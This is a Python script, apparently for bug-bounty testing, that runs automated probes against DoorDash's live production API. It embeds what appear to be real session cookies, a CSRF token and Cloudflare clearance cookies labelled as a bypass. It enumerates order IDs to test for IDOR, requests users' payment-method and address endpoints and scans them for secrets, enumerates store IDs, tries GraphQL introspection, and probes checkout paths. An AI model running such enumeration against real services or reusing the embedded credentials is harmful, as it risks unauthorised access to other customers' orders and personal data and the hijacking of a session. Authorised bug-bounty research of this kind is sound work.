#!/usr/bin/env python3
"""
DoorDash Authenticated Testing Script
Bug Bounty: Testing for IDOR, Information Disclosure, Business Logic
"""

import requests
import json
import time
from datetime import datetime

# ==================== COOKIES DE SESIÓN ====================
COOKIES = {
    # Cookies principales de DoorDash
    'dd_session_id': 'sx_add9e134e4f94056af2d0a0f3447fc97',
    'ddweb_session_id': '04166223-1011-4ca6-a8a2-ea9744e95419:0:019bb53b-a7e0-732f-b701-0e3a96962ad9',
    'authState': '2fc3c874-12a5-408f-a2b4-a272bf7c2708',
    'dd_device_id': 'dx_b3754c167f85444eaad06cb00e35210a',
    'dd_device_session_id': 'fa0e6a7b-aa26-4b60-af8d-0a8ea743ed27',
    'csrf_token': 'heoKxB3Y1JUCXUy8zT0cwbHA5JVE1xra9EskkZ4EWnYZNpYt8O56IPG0K7D4vmIF',
    'dd_cx_logged_in': 'true',
    'dd_market_id': '187',
    
    # Cloudflare bypass
    'cf_clearance': 'H3ajaF5mJGlJnnUkp9I.vNhapY7EBqXZOLxP_WHh.iM-1768272145-1.2.1.1-Zqmf4tWs23I2O5wdlVGIxPGv9B8eyK2f.iLQ1A3Q3ZFiVewtZzrIgtFQC83coIaNLwbgmaELA7fjiqiTLQ2WNlfwWyuj1ayvK0e6CcfvDcizhLT_B3Ba7Imtno0W7X.5LjOvb.LTViiU9RZzYHFVC8158zPEVJs7j.rc2VqDBqXbOBmui2UFp61ewsyxamo7OVm1jnvlcLb8FEVquhg.Sg2Lj6Hw3VS9U78an8BTkEMQLvpLhLbhSbaGi8k5pRw3',
    '__cf_bm': 'o21GCjYX_E2ASwHp_6gIIEI41xHIz2kw_qsgjkZLGfI-1768272741-1.0.1.1-MvJWAVk7PhNX44RpkdNk3FAzbSnDyrYrsEy2zvD3FKLulPsshR3x3mwf0klDX11RX6Xu3.IM7xjM8AZTy7G9w5Z2VJjbC3bccml69F0WnWz912P1z9d9AVhMEaNQM2gs',
    '_cfuvid': 'F0zaoXGxzKZZ8YD0n5C57qzQBYm7IunCnLthWn_4ntY-1768272741423-0.0.1.1-604800000',
}

HEADERS = {
    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36',
    'Accept': 'application/json, text/plain, */*',
    'Accept-Language': 'en-US,en;q=0.9',
    'Referer': 'https://www.doordash.com/',
    'Origin': 'https://www.doordash.com',
    'X-Experience-Id': 'doordash',
    'X-Csrf-Token': 'heoKxB3Y1JUCXUy8zT0cwbHA5JVE1xra9EskkZ4EWnYZNpYt8O56IPG0K7D4vmIF',
}

# ==================== FUNCIONES DE TESTING ====================

def test_endpoint(url, method='GET', data=None, description=""):
    """Test an endpoint and return results"""
    print(f"\n[*] Testing: {description}")
    print(f"    URL: {url}")
    
    try:
        if method == 'GET':
            response = requests.get(url, cookies=COOKIES, headers=HEADERS, timeout=10)
        elif method == 'POST':
            response = requests.post(url, cookies=COOKIES, headers=HEADERS, json=data, timeout=10)
        
        print(f"    Status: {response.status_code}")
        
        # Check for interesting responses
        if response.status_code == 200:
            try:
                json_data = response.json()
                print(f"    ✓ Success! Response size: {len(str(json_data))} chars")
                return {'status': response.status_code, 'data': json_data, 'vuln': False}
            except:
                print(f"    ✓ Success! Response size: {len(response.text)} chars")
                return {'status': response.status_code, 'data': response.text[:500], 'vuln': False}
        elif response.status_code == 403:
            print(f"    ✗ Forbidden - Access Denied")
        elif response.status_code == 401:
            print(f"    ✗ Unauthorized - Session might be expired")
        else:
            print(f"    - Response: {response.text[:200]}")
        
        return {'status': response.status_code, 'data': None, 'vuln': False}
    
    except Exception as e:
        print(f"    ✗ Error: {str(e)}")
        return {'status': 0, 'data': None, 'vuln': False}


def test_idor_orders():
    """Test for IDOR in order endpoints"""
    print("\n" + "="*60)
    print("TESTING: IDOR in Orders")
    print("="*60)
    
    # Try common order ID patterns
    order_patterns = [
        # Numeric IDs
        *[f"{i}" for i in range(1, 20)],
        # UUID patterns (sample)
        "00000000-0000-0000-0000-000000000001",
        "11111111-1111-1111-1111-111111111111",
    ]
    
    findings = []
    
    for order_id in order_patterns:
        url = f"https://www.doordash.com/api/v1/orders/{order_id}"
        result = test_endpoint(url, description=f"Order ID: {order_id}")
        
        if result['status'] == 200:
            findings.append({
                'type': 'IDOR - Order Access',
                'url': url,
                'order_id': order_id,
                'severity': 'HIGH'
            })
            print(f"    ⚠️  POTENTIAL IDOR: Can access order {order_id}")
        
        time.sleep(0.5)  # Rate limiting
    
    return findings


def test_user_endpoints():
    """Test user-related endpoints"""
    print("\n" + "="*60)
    print("TESTING: User Endpoints")
    print("="*60)
    
    endpoints = [
        '/api/v1/consumer/me',
        '/api/v1/consumer/profile',
        '/api/v1/consumer/addresses',
        '/api/v1/consumer/payment_methods',
        '/api/v1/consumer/order_history',
        '/api/v1/consumer/favorites',
        '/api/v2/consumer/me',
    ]
    
    findings = []
    
    for endpoint in endpoints:
        url = f"https://www.doordash.com{endpoint}"
        result = test_endpoint(url, description=f"User endpoint: {endpoint}")
        
        if result['status'] == 200 and result['data']:
            # Check for sensitive data exposure
            data_str = str(result['data']).lower()
            if any(keyword in data_str for keyword in ['ssn', 'credit_card', 'password', 'token', 'secret']):
                findings.append({
                    'type': 'Information Disclosure',
                    'url': url,
                    'severity': 'CRITICAL',
                    'note': 'Sensitive data exposed'
                })
                print(f"    🚨 CRITICAL: Sensitive data found!")
        
        time.sleep(0.5)
    
    return findings


def test_restaurant_endpoints():
    """Test restaurant-related endpoints"""
    print("\n" + "="*60)
    print("TESTING: Restaurant Endpoints")
    print("="*60)
    
    # Try to enumerate restaurants
    restaurant_ids = range(1, 50)
    
    findings = []
    
    for rest_id in restaurant_ids:
        url = f"https://www.doordash.com/api/v1/store/{rest_id}"
        result = test_endpoint(url, description=f"Restaurant ID: {rest_id}")
        
        if result['status'] == 200:
            print(f"    ✓ Restaurant {rest_id} accessible")
        
        time.sleep(0.3)
    
    return findings


def test_graphql_endpoints():
    """Test GraphQL API for information disclosure"""
    print("\n" + "="*60)
    print("TESTING: GraphQL Endpoints")
    print("="*60)
    
    graphql_url = "https://www.doordash.com/graphql"
    
    # Introspection query
    introspection_query = {
        "query": '''
        {
            __schema {
                queryType {
                    name
                }
                types {
                    name
                    kind
                }
            }
        }
        '''
    }
    
    result = test_endpoint(graphql_url, method='POST', data=introspection_query, 
                          description="GraphQL Introspection")
    
    if result['status'] == 200:
        print("    🔍 GraphQL introspection enabled - can discover all queries!")
        return [{'type': 'GraphQL Introspection Enabled', 'severity': 'MEDIUM'}]
    
    return []


def test_price_manipulation():
    """Test for price manipulation vulnerabilities"""
    print("\n" + "="*60)
    print("TESTING: Price Manipulation")
    print("="*60)
    
    # This would require knowing the cart/checkout flow
    # For now, just test if we can access cart endpoints
    
    cart_endpoints = [
        '/api/v1/cart',
        '/api/v1/checkout',
        '/api/v1/order/checkout',
    ]
    
    findings = []
    
    for endpoint in cart_endpoints:
        url = f"https://www.doordash.com{endpoint}" 
        result = test_endpoint(url, description=f"Cart/Checkout: {endpoint}")
        
        if result['status'] == 200:
            findings.append({
                'type': 'Accessible Checkout Endpoint',
                'url': url,
                'note': 'Further testing needed for price manipulation'
            })
    
    return findings


def test_api_discovery():
    """Discover API endpoints"""
    print("\n" + "="*60)
    print("TESTING: API Endpoint Discovery")
    print("="*60)
    
    # Common API paths
    api_paths = [
        '/api/v1/',
        '/api/v2/',
        '/api/v3/',
        '/api/docs',
        '/api/swagger',
        '/api/graphql',
        '/.well-known/api',
    ]
    
    for path in api_paths:
        url = f"https://www.doordash.com{path}"
        test_endpoint(url, description=f"API Discovery: {path}")
        time.sleep(0.3)


# ==================== MAIN EXECUTION ====================

def main():
    print("="*70)
    print(" DoorDash Bug Bounty - Authenticated Testing")
    print(" Target: doordash.com (0 resolved reports)")
    print(" Bounty: $50 - $12,000")
    print("="*70)
    print(f"\nStarted: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
    
    all_findings = []
    
    # Run all tests
    print("\n[+] Starting automated testing...")
    
    all_findings.extend(test_user_endpoints())
    all_findings.extend(test_idor_orders())
    all_findings.extend(test_restaurant_endpoints())
    all_findings.extend(test_graphql_endpoints())
    all_findings.extend(test_price_manipulation())
    test_api_discovery()
    
    # Summary
    print("\n" + "="*70)
    print(" TESTING COMPLETE - SUMMARY")
    print("="*70)
    
    if all_findings:
        print(f"\n🎯 TOTAL FINDINGS: {len(all_findings)}")
        
        for i, finding in enumerate(all_findings, 1):
            print(f"\n[{i}] {finding.get('type', 'Unknown')}")
            print(f"    Severity: {finding.get('severity', 'N/A')}")
            if 'url' in finding:
                print(f"    URL: {finding['url']}")
            if 'note' in finding:
                print(f"    Note: {finding['note']}")
        
        # Save findings
        with open('doordash_findings.json', 'w') as f:
            json.dump(all_findings, f, indent=2)
        print(f"\n✓ Findings saved to: doordash_findings.json")
    
    else:
        print("\n✓ No vulnerabilities found in automated testing")
        print("  Recommended: Manual testing of business logic")
    
    print(f"\nFinished: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
    print("="*70)


if __name__ == "__main__":
    main()
